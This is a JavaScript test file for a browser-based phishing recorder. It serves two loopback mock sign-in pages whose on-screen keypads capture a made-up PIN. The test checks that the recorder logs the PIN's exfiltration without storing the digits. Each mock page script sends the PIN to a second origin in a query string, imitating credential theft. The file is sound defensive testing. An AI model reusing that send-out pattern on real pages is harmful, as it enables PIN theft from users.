'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// Text put in a field without an input event, by clicks on an on-screen keypad. Bank
// sign-in pages, and the phishing pages that copy them, fill a PIN from key clicks: no key is pressed and no input event fires, so the
// recorder never knew the value and gave no finding when it left; and each click was journaled with the key's label and position, and
// a picture was taken, so the journal held the PIN digit by digit.
// Page A: a readonly password field filled by clicks on a table of buttons (digits in a mixed order, a C key). Page B: no field at
// all: the page keeps the digits in a variable and shows them in a div. Each sends the digits to its own site under "pin", to another
// site (localhost, while the page is 127.0.0.1) bare in a query, and once inside a longer number, which must give nothing.
// Expected: an on-screen-keypad event; key clicks journaled without label, name, position or picture; field-value-set events with
// lengths only (page A); typed-secret-sent for the two real sends, the other-site one rated high by the case model; the digits in no
// event but the requests the page sent; DOM snapshots and mutation samples without them. Loopback only; a made-up code.
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib');
const root = path.join(__dirname, '..');
const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
const CODE = '482913'; // made up
const ORDER = ['7', '2', '9', '4', '0', '5', '1', '8', '3', '6'];

const SEND = `function go(code) { var other = location.protocol + '//localhost:' + location.port;
  fetch('/hit/pin', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ user: 'someone', pin: code }) });
  fetch(other + '/hit/other?p=' + code, { mode: 'no-cors' });
  fetch('/hit/lat', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ lat: Number('51.' + code) }) }); }`;
const PAGE_A = `<!doctype html><html><body><h1>Sign in</h1><form onsubmit="return false"><input id="disp" type="password" name="pin" readonly aria-label="PIN" style="width:160px">
<table id="pad">${[0, 1, 2].map((r) => '<tr>' + ORDER.slice(r * 4, r * 4 + 4).map((d) => `<td><button type="button" style="width:48px;height:48px">${d}</button></td>`).join('') + (r === 2 ? '<td><button type="button" style="width:48px;height:48px">C</button></td>' : '') + '</tr>').join('')}</table></form>
<script>${SEND}
var disp = document.getElementById('disp'); var sent = false;
document.getElementById('pad').addEventListener('click', function (e) { var b = e.target.closest('button'); if (!b) return; if (b.textContent === 'C') { disp.value = ''; return; } disp.value += b.textContent; if (disp.value.length === 6 && !sent) { sent = true; go(disp.value); } });
</script></body></html>`;
const PAGE_B = `<!doctype html><html><body><h1>Enter your passcode</h1><div id="show" style="height:30px;font-size:24px"></div>
<div id="pad" style="width:220px">${ORDER.map((d) => `<span class="key" style="display:inline-block;width:48px;height:48px;line-height:48px;text-align:center;border:1px solid #888;margin:2px;cursor:pointer">${d}</span>`).join('')}</div>
<script>${SEND}
var held = ''; var sent = false;
document.getElementById('pad').addEventListener('click', function (e) { if (!e.target.classList.contains('key')) return; held += e.target.textContent; document.getElementById('show').textContent = held; if (held.length === 6 && !sent) { sent = true; go(held); } });
</script></body></html>`;

function run(PAGE, id) {
  return new Promise((resolve, reject) => {
    const hits = new Map();
    const srv = http.createServer((q, s) => {
      if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); }
      if (q.url.startsWith('/hit/')) { const b = []; q.on('data', (d) => b.push(d)); q.on('end', () => { hits.set(q.url.split('?')[0], q.url + ' ' + Buffer.concat(b).toString()); s.end('ok'); }); return; }
      s.end('');
    });
    srv.listen(0, () => {
      const env = { ...process.env, FWR_LURE: JSON.stringify({ id, url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_CLICK_KEYS: CODE.split('').join(','), FWR_LURE_AFTER_TYPE_MS: '3500' };
      const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
      child.on('exit', (code) => { srv.close(); resolve({ code, log, hits }); });
      child.on('error', reject);
    });
  });
}
function filesUnder(dir) { const out = []; for (const f of fs.readdirSync(dir)) { const p = path.join(dir, f); if (fs.statSync(p).isDirectory()) out.push(...filesUnder(p)); else out.push(p); } return out; }

async function check(PAGE, id, hasField) {
  const { code, log, hits } = await run(PAGE, id);
  assert.equal(code, 0, log.slice(-1500)); const m = log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
  assert.ok((hits.get('/hit/pin') || '').includes('"pin":"' + CODE + '"'), id + ': the page sent the digits clicked: ' + log.slice(-500));
  const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const ev = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString().split(String.fromCharCode(10)).filter(Boolean).map(JSON.parse);
  assert.equal(ev.filter((e) => e.type === 'on-screen-keypad').length, 1, id + ': the keypad is announced once');
  const clicks = ev.filter((e) => e.type === 'click' && e.keypad_key); assert.equal(clicks.length, 6, id + ': six key clicks: ' + clicks.length);
  for (const e of ev.filter((x) => x.keypad_key)) { assert.ok(e.position_withheld === true && e.x === undefined && e.y === undefined && e.window_fx === undefined, id + ': no position on a key event (' + e.type + ')'); assert.ok(!e.target.text && !e.target.accessible_name && !e.target.coordinates && !e.target.attributes, id + ': no label, name or place of the key: ' + JSON.stringify(e.target)); }
  const digitText = ev.filter((e) => /^(click|pointerdown|pointerup|hover|focusin|focusout|keydown)$/.test(e.type) && e.target && /^[0-9]$/.test(String(e.target.text || e.target.accessible_name || '')));
  assert.equal(digitText.length, 0, id + ': no pointer, hover or focus event names a digit key: ' + JSON.stringify(digitText.map((e) => [e.type, e.target.text])));
  const shots = ev.filter((e) => e.type === 'screenshot' && /click/.test(String(e.reason || e.trigger || ''))); assert.equal(shots.length, 0, id + ': no picture at a key click: ' + JSON.stringify(shots.map((e) => e.reason || e.trigger)));
  if (hasField) { const sets = ev.filter((e) => e.type === 'field-value-set'); assert.ok(sets.length >= 6, id + ': the field’s changes are journaled: ' + sets.length); assert.deepEqual(sets.slice(0, 6).map((e) => e.change.to_length), [1, 2, 3, 4, 5, 6]); assert.ok(sets.every((e) => e.field.value === undefined && e.field.value_hash === undefined && e.readonly === true), 'lengths only'); }
  const byId = new Map(ev.map((e) => [e.event_id, e])); const rel = (u) => String(u || '').replace(/^\w+:\/\/[^/]+/, '').split('?')[0];
  const sent = ev.filter((e) => e.type === 'typed-secret-sent').map((e) => ({ at: rel((byId.get(e.ref_event_id) || {}).url), enc: e.encoding, keys: e.keypad_keys, same: e.same_site }));
  const at = (u) => sent.find((f) => f.at === u);
  assert.ok(at('/hit/pin') && /as the value of "pin"/.test(at('/hit/pin').enc) && at('/hit/pin').keys === 6 && at('/hit/pin').same === true, id + ': sent to its own site under pin: ' + JSON.stringify(sent));
  assert.ok(at('/hit/other') && /the characters joined, as written/.test(at('/hit/other').enc) && at('/hit/other').same === false, id + ': sent to another site: ' + JSON.stringify(sent));
  assert.ok(!at('/hit/lat'), id + ': the digits inside a longer number are not the code');
  const holding = ev.filter((e) => JSON.stringify(e).includes(CODE)).filter((e) => !(e.type === 'artifact-created' && String(e.source_url || '').includes(CODE))).map((e) => e.type); assert.ok(holding.every((t) => /^network-|^websocket-/.test(t)), id + ': only what the page sent holds the digits: ' + JSON.stringify([...new Set(holding)]));
  for (const k of [4, 5]) assert.ok(!ev.some((e) => !/^network-|^artifact-created$/.test(e.type) && JSON.stringify(e).includes('"' + CODE.slice(0, k) + '"')), id + ': nor a part of them as a text of its own');
  const snaps = ev.filter((e) => e.type === 'dom-snapshot'); for (const sn of snaps) { const f = filesUnder(dir).find((x) => path.basename(x).startsWith(sn.sha256)); const html = fs.readFileSync(f, 'utf8'); assert.ok(!html.includes('>' + CODE + '<') && !html.includes('value="' + CODE + '"'), id + ': no digits shown in snapshot ' + sn.reason); }
  const M = require('../lib/case-model'); ev.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); }); const mod = M.buildCaseModel({ manifest: { case_id: m[1] }, events: ev, artifacts: [] }); const obs = M.deriveObservations(mod, mod.events || ev, M.extractIndicators(mod, mod.events || ev)).filter((o) => o.id === 'keypad-code-sent');
  assert.ok(obs.some((o) => o.weight === 'high' && /sent to localhost, a different site from the page/.test(o.title)) && obs.some((o) => o.weight === 'info' && /the page's own site/.test(o.title)), id + ': rated by where it went: ' + JSON.stringify(obs.map((o) => [o.weight, o.title])));
  const v = await verifyCase(dir); assert.equal(v.valid, true, id + ': the case verifies: ' + JSON.stringify(v.issues || []).slice(0, 600));
  return { findings: sent.length, key_clicks: clicks.length };
}

(async () => {
  const a = await check(PAGE_A, 'keypad-field', true);
  const b = await check(PAGE_B, 'keypad-no-field', false);
  console.log(JSON.stringify({ ok: true, test: 'a code entered by clicks on an on-screen keypad, then sent', with_field: a, without_field: b }));
})().catch((e) => { console.error(e && e.stack || e); process.exit(1); });
